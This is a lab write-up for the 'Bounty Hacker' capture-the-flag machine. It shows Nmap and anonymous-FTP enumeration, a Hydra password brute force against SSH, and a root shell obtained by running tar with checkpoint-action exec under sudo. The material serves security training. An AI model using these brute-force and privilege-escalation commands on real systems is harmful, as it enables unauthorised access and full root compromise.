+++
title = 'Bounty Hacker'
description = 'Bounty Hacker is an easy Linux machine focused on FTP enumeration, credential discovery, and SSH password attacks.'
date = '2026-12-20'
difficulty = 'Easy' 
draft = false
featured = false
icon = 'fa-solid fa-sack-dollar'
+++
# Objective

The objective is to gain access to the machine using the information exposed through the FTP service and obtain root privileges by taking advantage of an insecure sudo configuration.

## Skills

- Port enumeration.
- Anonymous FTP enumeration.
- Credential discovery.
- SSH brute force using Hydra.
- Linux file system enumeration.
- Privilege escalation through sudo.

---

# 1. Reconnaissance

## Port scanning

We perform an Nmap scan against the identified ports to obtain information about the available services and their versions.

```bash
nmap -p 21,22,80 -sCV 10.128.155.168 -oN nmapscan
```

The scan returns the following services:

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

## Open ports found

| Port | Service | Version |
| --- | --- | --- |
| 21/TCP | FTP | vsftpd 3.0.5 |
| 22/TCP | SSH | OpenSSH 8.2p1 |
| 80/TCP | HTTP | Apache 2.4.41 |

One of the most interesting results is obtained from the `ftp-anon` script:

```text
Anonymous FTP login allowed (FTP code 230)
```

This indicates that the FTP server allows anonymous authentication. For this reason, we begin investigating this service.

---

# 2. FTP enumeration

## Anonymous FTP access

We connect to the FTP server using the `anonymous` username.

```bash
ftp 10.128.155.168
```

```text
220 (vsFTPd 3.0.5)
Name (10.128.155.168:root): anonymous
230 Login successful.
```

The server accepts the connection without requiring credentials associated with a specific user account.

We list the contents of the FTP directory.

```text
ftp> dir
550 Permission denied.
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-rw-r--    1 ftp ftp    418 Jun 07  2020 locks.txt
-rw-rw-r--    1 ftp ftp     68 Jun 07  2020 task.txt
226 Directory send OK.
```

Although the initial listing attempt returns an error, the client manages to retrieve the directory listing. We find two interesting files: `task.txt` and `locks.txt`.

## Credential discovery

After retrieving the files, we inspect their contents locally, starting with `task.txt`.

```bash
cat task.txt
```

```text
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

The task list is signed by `lin`, which gives us a potential username for the SSH service.

We then inspect `locks.txt`.

```bash
cat locks.txt
```

```text
rEddrAGON
ReDdr4g0nSynd!cat3
[...]
```

The file contains a list of possible passwords. Combined with the username obtained from `task.txt`, this provides the information needed to attempt authentication through SSH.

---

# 3. Initial access

## SSH brute force

We use Hydra to perform a dictionary-based password attack against the SSH service within the TryHackMe lab. The username is `lin`, and `locks.txt` is used as the password list.

```bash
hydra -l lin -P locks.txt ssh://10.128.155.168
```

The attack returns a valid password for the user.

```text
[22][ssh] host: 10.128.155.168   login: lin   password: RedDr4gonSynd1cat3
1 of 1 target successfully completed, 1 valid password found
```

Using the credentials obtained with Hydra, we can authenticate through SSH as `lin`.

```bash
ssh lin@10.128.155.168
```

## Obtaining the user flag

Once inside the machine, we find the `user.txt` file in the user's Desktop directory.

```bash
cd ~/Desktop
ls -la
cat user.txt
```

```text
[REDACTED]
```

This is how we obtain the first flag of the machine.

---

# 4. Privilege escalation

## Sudo permissions enumeration

Once we have access to the system, we check which commands the current user is allowed to execute with elevated privileges.

```bash
sudo -l
```

We obtain the following permission:

```text
User lin may run the following commands on ip-10-128-155-168:
    (root) /bin/tar
```

This configuration allows `lin` to execute `tar` as root using sudo. Unlike a NOPASSWD rule, this permission requires authentication in the recorded session.

Although `tar` is normally used to create and extract archives, it also supports executing external commands through its checkpoint functionality.

## Exploiting tar

We take advantage of this functionality to execute a shell with root privileges.

```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

The `--checkpoint` option establishes a checkpoint interval, while `--checkpoint-action` specifies the action to execute when a checkpoint is reached. Since `tar` is executed through sudo, the resulting shell runs with root privileges.

We verify our privileges using `whoami`.

```text
# whoami
root
```

## Obtaining the root flag

With root privileges, we can access the `/root` directory and read the final flag.

```bash
cd /root
ls
cat root.txt
```

```text
[REDACTED]
```

We obtain the final flag and complete the machine.

---

# 5. Conclusion

Bounty Hacker demonstrates how anonymous access to sensitive files, exposed credentials, and insecure sudo permissions can lead to the complete compromise of a Linux system.

Initial access is achieved by enumerating the FTP service and performing a dictionary attack against SSH. Root access is then obtained by exploiting the command execution functionality of `tar` through sudo.

## Identified vulnerabilities

- Anonymous FTP access to sensitive files.
- Exposure of a username and potential passwords.
- SSH authentication using a password contained in the exposed wordlist.
- Insecure sudo permissions allowing command execution as root through `tar`.
